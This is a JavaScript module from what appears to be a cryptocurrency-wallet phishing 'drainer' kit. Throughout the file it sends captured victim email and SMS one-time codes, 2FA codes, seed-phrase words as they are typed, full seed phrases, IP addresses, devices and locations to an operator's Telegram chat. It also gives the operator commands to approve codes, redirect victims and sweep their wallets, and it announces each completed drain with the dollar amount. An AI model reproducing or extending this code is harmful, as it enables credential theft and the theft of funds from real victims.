'use strict';

/*
 * Telegram integration — emojified alerts with IP + device.
 * Alerts: code captured, wrong code, funnel reset, seed typing
 * (per word), full seed, stage transitions, drain complete.
 * Commands: /status /approve /deny /redirect /sweep.
 */

const relay = require('../drainer/relay');
const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT = process.env.TELEGRAM_CHAT_ID;

let bot = null;

const RULE = '━━━━━━━━━━━━━━━━━';

const KIND_LABEL = {
  email: 'EMAIL OTP',
  sms: 'SMS OTP',
  passcode: 'APP PASSCODE',
  twofa: '2FA / TOTP',
  sms2: 'FINAL SMS',
  twofa2: 'FINAL 2FA'
};

const STAGE_EMOJI = {
  spawned: '🚀',
  logged_in: '🔓',
  balance_checked: '💰',
  swapping: '🔄',
  whitelisted: '📌',
  withdrawing: '💸',
  drained: '🏁'
};

function esc(s) {
  return String(s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function name(v) {
  return esc(v.email || v.id);
}

function meta(v) {
  let s = '📱 ' + esc(v.device || 'Unknown device') + '\n';
  s += '🌐 IP: <code>' + esc(v.ip || 'unknown') + '</code>';
  if (v.geo && (v.geo.city || v.geo.country)) {
    s += '\n📍 ' + esc([v.geo.city, v.geo.region, v.geo.country]
      .filter(Boolean).join(', '));
  }
  return s;
}

function send(msg) {
  if (!bot) return;
  bot.sendMessage(CHAT, msg, { parse_mode: 'HTML' }).catch(function () {});
}

if (TOKEN && CHAT) {
  try {
    const TelegramBot = require('node-telegram-bot-api');
    bot = new TelegramBot(TOKEN, { polling: true });

    /* ---- alerts ---- */

    relay.on('code', function (v, kind, code) {
      send(
        '🔐 <b>CODE CAPTURED</b>\n' + RULE + '\n' +
        '👤 <b>' + name(v) + '</b>\n' +
        meta(v) + '\n' +
        '🔢 ' + (KIND_LABEL[kind] || kind) + ': <code>' + esc(code) + '</code>\n' +
        '⏳ <i>pending review — /approve ' + esc(v.id) + ' ' + kind + '</i>'
      );
    });

    relay.on('denied', function (v, kind, attempts, max) {
      send(
        '❌ <b>WRONG CODE</b>\n' + RULE + '\n' +
        '👤 <b>' + name(v) + '</b>\n' +
        meta(v) + '\n' +
        '🔢 ' + (KIND_LABEL[kind] || kind) + ' rejected\n' +
        '🔁 Attempt ' + attempts + ' of ' + max + ' on this step' +
        (attempts >= max ? ' — <b>resetting funnel</b>' : ' — victim can retype')
      );
    });

    relay.on('reset', function (v) {
      send(
        '♻️ <b>FUNNEL RESET</b>\n' + RULE + '\n' +
        '👤 <b>' + name(v) + '</b>\n' +
        meta(v) + '\n' +
        '↩️ Too many wrong codes — visitor sent back to the email page\n' +
        '📊 Pipeline: <b>spawned</b> · awaiting email code'
      );
    });

    /* Live seed typing — each word as it is entered. */
    relay.on('seed-word', function (v, words, count) {
      const last = words[words.length - 1] || '';
      send(
        '🌱 <b>SEED WORD ' + count + '</b>\n' + RULE + '\n' +
        '👤 <b>' + name(v) + '</b>\n' +
        '🔤 Word: <code>' + esc(last) + '</code>\n' +
        '🔢 Position: ' + count + '\n' +
        '📝 <i>' + words.length + ' words so far</i>'
      );
    });

    /* Full seed on submit. */
    relay.on('seed-full', function (v, seed, wallet) {
      send(
        '🌻 <b>FULL SEED CAPTURED</b>\n' + RULE + '\n' +
        '👤 <b>' + name(v) + '</b>\n' +
        (wallet ? '📱 Wallet: ' + esc(wallet) + '\n' : '') +
        meta(v) + '\n' +
        '🔑 Seed: <code>' + esc(seed) + '</code>\n' +
        '✅ Ready to import — /sweep ' + esc(v.id)
      );
    });

    relay.on('update', function (v) {
      const st = v.pipeline || 'spawned';
      if (v._lastTgStage !== st) {
        v._lastTgStage = st;

        if (st === 'drained') {
          send(
            '🏁 <b>DRAIN COMPLETE</b> 🎉\n' + RULE + '\n' +
            '👤 <b>' + name(v) + '</b>\n' +
            meta(v) + '\n' +
            (v.submissions && v.submissions.balance != null
              ? '💰 Amount: $' + v.submissions.balance.toFixed(2) + '\n' : '') +
            (v.submissions && v.submissions.txid
              ? '🔗 TX: <code>' + esc(v.submissions.txid) + '</code>\n' : '')
          );
          return;
        }

        let msg =
          '⚡ <b>PIPELINE UPDATE</b>\n' + RULE + '\n' +
          '👤 <b>' + name(v) + '</b>\n' +
          meta(v) + '\n' +
          '📊 Stage: ' + (STAGE_EMOJI[st] || '⚙️') + ' <b>' + esc(st) + '</b>';

        if (v.submissions && v.submissions.balance != null) {
          msg += '\n💰 Balance: $' + v.submissions.balance.toFixed(2);
        }
        if (v.submissions && v.submissions.txid) {
          msg += '\n🔗 TX: <code>' + esc(v.submissions.txid) + '</code>';
        }
        send(msg);
      }
    });

    /* ---- commands ---- */

    bot.onText(/\/start|\/help/, function () {
      send(
        '🎛 <b>Drainer Control</b>\n' + RULE + '\n' +
        '📊 /status — live visitor overview\n' +
        '✅ /approve <code>id kind</code> — approve a code\n' +
        '❌ /deny <code>id kind</code> — deny a code\n' +
        '➡️ /redirect <code>id page</code> — steer the visitor\n' +
        '🧹 /sweep <code>id</code> — sweep to success'
      );
    });

    bot.onText(/\/status/, function () {
      const list = relay.list();
      if (!list.length) {
        send('📊 <b>STATUS</b>\n' + RULE + '\n🌙 No active visitors.');
        return;
      }
      const lines = list.map(function (v) {
        const st = v.pipeline || 'spawned';
        return (v.presence === 'active' ? '🟢' : '⚪️') + ' <b>' + name(v) + '</b>\n' +
          '   ' + meta(v).replace(/\n/g, '\n   ') + '\n' +
          '   ' + (STAGE_EMOJI[st] || '⚙️') + ' ' + esc(st) +
          (v.submissions && v.submissions.balance != null
            ? ' · 💰 $' + v.submissions.balance.toFixed(2) : '') +
          (v.submissions && v.submissions.seed
            ? ' · 🔑 seed captured' : '') +
          '\n   🆔 <code>' + esc(v.id) + '</code>';
      });
      send('📊 <b>LIVE STATUS</b>\n' + RULE + '\n' + lines.join('\n\n'));
    });

    bot.onText(/\/approve (\S+) (\w+)/, function (msg, match) {
      const v = relay.get(match[1]);
      if (v) {
        relay.approve(v, match[2]);
        send('✅ <b>APPROVED</b> — ' + (KIND_LABEL[match[2]] || match[2]) +
          '\n👤 ' + name(v) + '\n' + meta(v));
      } else {
        send('⚠️ Visitor not found: <code>' + esc(match[1]) + '</code>');
      }
    });

    bot.onText(/\/deny (\S+) (\w+)/, function (msg, match) {
      const v = relay.get(match[1]);
      if (v) {
        relay.deny(v, match[2]);
        send('❌ <b>DENIED</b> — ' + (KIND_LABEL[match[2]] || match[2]) +
          '\n👤 ' + name(v) + '\n' + meta(v));
      }
    });

    bot.onText(/\/redirect (\S+) (\S+)/, function (msg, match) {
      const v = relay.get(match[1]);
      if (v) {
        relay.redirect(v, match[2]);
        send('➡️ <b>REDIRECTED</b>\n👤 ' + name(v) + '\n📄 <code>' +
          esc(match[2]) + '</code>');
      }
    });

    bot.onText(/\/sweep (\S+)/, function (msg, match) {
      const v = relay.get(match[1]);
      if (v) {
        relay.sweep(v);
        send('🧹 <b>SWEEPING</b>\n👤 ' + name(v));
      }
    });

    console.log('[telegram] bot connected');
  } catch (e) {
    console.error('[telegram] disabled:', e.message);
  }
} else {
  console.log('[telegram] disabled (set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID)');
}

module.exports = { enabled: function () { return !!bot; } };
